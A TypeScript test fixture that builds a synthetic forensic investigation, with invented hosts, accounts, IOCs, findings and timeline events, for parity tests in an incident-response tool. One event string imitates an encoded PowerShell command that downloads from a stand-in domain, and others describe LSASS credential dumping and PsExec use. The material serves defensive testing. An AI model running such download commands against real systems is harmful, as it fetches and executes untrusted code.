// A synthetic multi-host case for the #3664 parity tests: every yielding sibling must give exactly
// what its one-go original gives on it. Deterministic (no randomness, fixed timestamps), with the
// shapes the derives branch on: alias spellings of one host (short name / FQDN), DOMAIN\user and UPN
// accounts, IOCs observed by several tools across hosts, a mentioned network IOC, a merged alias
// value, enrichment verdicts, Critical/High findings, next steps and an open collect question.
// All names, domains and addresses are invented (RFC 5737 / example TLDs).

import type {
  Finding,
  ForensicEvent,
  InvestigationState,
  IOC,
  Severity,
} from "../../../src/analysis/stateTypes.js";
import { emptyState } from "../../../src/analysis/stateTypes.js";
import { buildHostAliasIndex, type HostAliasIndex } from "../../../src/analysis/hostAlias.js";

const HOSTS = ["WIN11", "WIN11.lab.example", "WS-DEV-01", "DB-01", "FS-02", "WS-HR-01"];
const ACCOUNTS = ["LAB\\jdoe", "LAB\\svc_backup", "a.smith@lab.example", "LAB\\admin2"];
const TOOLS = ["Sysmon", "THOR", "Velociraptor", "Zeek"];
const SEVERITIES: Severity[] = ["Info", "Low", "Medium", "High", "Critical"];
const TECHNIQUES = [[], ["T1071"], ["T1021.002"], ["T1003.001"], ["T1059.001"], ["T1547.001"], []];

const IOCS: IOC[] = [
  { id: "i1", type: "domain", value: "c2.badcdn.example", firstSeen: "2026-01-01T00:00:00Z" },
  { id: "i2", type: "ip", value: "203.0.113.8", firstSeen: "2026-01-01T00:00:00Z" },
  {
    id: "i3",
    type: "hash",
    value: "aa".repeat(32),
    firstSeen: "2026-01-01T00:00:00Z",
    enrichments: [{ source: "VirusTotal", verdict: "malicious", fetchedAt: "2026-01-02T00:00:00Z" }],
  },
  { id: "i4", type: "file", value: "C:\\Windows\\Temp\\stage.ps1", firstSeen: "2026-01-01T00:00:00Z" },
  { id: "i5", type: "process", value: "wdi-svc.exe", firstSeen: "2026-01-01T00:00:00Z" },
  {
    id: "i6",
    type: "domain",
    value: "update.qzxkvbt.example",
    firstSeen: "2026-01-01T00:00:00Z",
    provenance: "mentioned",
  },
  {
    id: "i7",
    type: "ip",
    value: "198.51.100.23",
    firstSeen: "2026-01-01T00:00:00Z",
    aliasValues: ["198.51.100.24"],
    enrichments: [{ source: "AbuseIPDB", verdict: "suspicious", fetchedAt: "2026-01-02T00:00:00Z" }],
  },
  { id: "i8", type: "ip", value: "WS-DEV-01", firstSeen: "2026-01-01T00:00:00Z" },
];

function description(i: number, host: string): string {
  const acct = ACCOUNTS[i % ACCOUNTS.length];
  switch (i % 9) {
    case 0:
      return `DNS query c2.badcdn.example by ${acct} on ${host}`;
    case 1:
      return `Network connection to 203.0.113.8:443 from wdi-svc.exe (${acct})`;
    case 2:
      return `File created C:\\Windows\\Temp\\stage.ps1 by ${acct}`;
    case 3:
      return `Logon type 3 from 198.51.100.24 user ${acct}`;
    case 4:
      return `powershell -enc ... iwr http://update.qzxkvbt.example/a by ${acct}`;
    case 5:
      return `PsExec service installed, target WS-DEV-01, account ${acct}`;
    case 6:
      return `Process C:\\Program Files\\Windows Defender\\MsMpEng.exe scanned 2031.0.1.2`;
    case 7:
      return `Benign telemetry on ${host}`;
    default:
      return `Connection 203.0.113.80 (not the IOC) and 11.203.0.113.8x noise`;
  }
}

function event(i: number): ForensicEvent {
  const host = HOSTS[i % HOSTS.length];
  const tools = i % 5 === 0 ? [TOOLS[0], TOOLS[1]] : i % 7 === 0 ? [] : [TOOLS[i % TOOLS.length]];
  const minute = String(i % 60).padStart(2, "0");
  const hour = String(8 + (Math.floor(i / 60) % 12)).padStart(2, "0");
  return {
    id: `e${i}`,
    timestamp: `2026-01-05T${hour}:${minute}:00Z`,
    description: description(i, host),
    severity: SEVERITIES[i % SEVERITIES.length],
    mitreTechniques: TECHNIQUES[i % TECHNIQUES.length],
    relatedFindingIds: i % 11 === 0 ? ["f1"] : [],
    sourceScreenshots: [],
    ...(i % 13 === 0 ? {} : { asset: i % 17 === 0 ? ` ${host} ` : host }),
    sources: tools,
    ...(i % 9 === 1 ? { dstIp: "203.0.113.8", processName: "wdi-svc.exe" } : {}),
    ...(i % 9 === 2 ? { path: "C:\\Windows\\Temp\\stage.ps1" } : {}),
    ...(i % 23 === 0 ? { sha256: "AA".repeat(32) } : {}),
  };
}

function finding(id: string, severity: Severity, techniques: string[], description: string): Finding {
  return {
    id,
    severity,
    title: `Finding ${id}`,
    description,
    relatedIocs: id === "f1" ? ["i3", "i5"] : [],
    sourceScreenshots: [],
    mitreTechniques: techniques,
    firstSeen: "2026-01-05T08:00:00Z",
    lastUpdated: "2026-01-05T08:00:00Z",
    status: "open",
  };
}

/**
 * The parity case. `withC2Finding` adds a High C2 finding, so the C2 phase is covered and the C2
 * directives are asked for by that finding's card instead of by an uncovered-phase task.
 */
export function parityState(count = 600, withC2Finding = false): InvestigationState {
  const s = emptyState("parity");
  return {
    ...s,
    forensicTimeline: Array.from({ length: count }, (_, i) => event(i)),
    iocs: IOCS.map((i) => ({ ...i })),
    findings: [
      finding("f1", "Critical", ["T1003.001"], "Credential dumping of LSASS by wdi-svc.exe on WS-DEV-01"),
      finding("f2", "High", ["T1059.001"], "Encoded PowerShell stage on WIN11"),
      ...(withC2Finding ? [finding("f3", "High", ["T1071"], "Beaconing to c2.badcdn.example")] : []),
      finding("f4", "Medium", [], "Odd service on FS-02"),
    ],
    nextSteps: [
      {
        id: "ns1",
        action: "Collect the PowerShell operational log",
        rationale: "Confirm the stage",
        priority: "high",
        pointer: "finding f2",
      },
      {
        id: "ns2",
        action: "Check DB-01 for exfiltration",
        rationale: "",
        priority: "medium",
        pointer: "DB-01",
      },
    ],
  };
}

/** An alias index that merges the short name and the FQDN, the shape loadHostAliasIndex builds. */
export function parityAliasIndex(): HostAliasIndex {
  return buildHostAliasIndex([], { win11: "win11.lab.example" });
}

/** Counts macrotask turns while `work` runs: 0 means it never handed the event loop a turn. */
export async function countTurns<T>(work: () => Promise<T>): Promise<{ result: T; turns: number }> {
  let turns = 0;
  let live = true;
  const tick = (): void => {
    if (!live) return;
    turns++;
    setImmediate(tick);
  };
  setImmediate(tick);
  try {
    const result = await work();
    return { result, turns };
  } finally {
    live = false;
  }
}
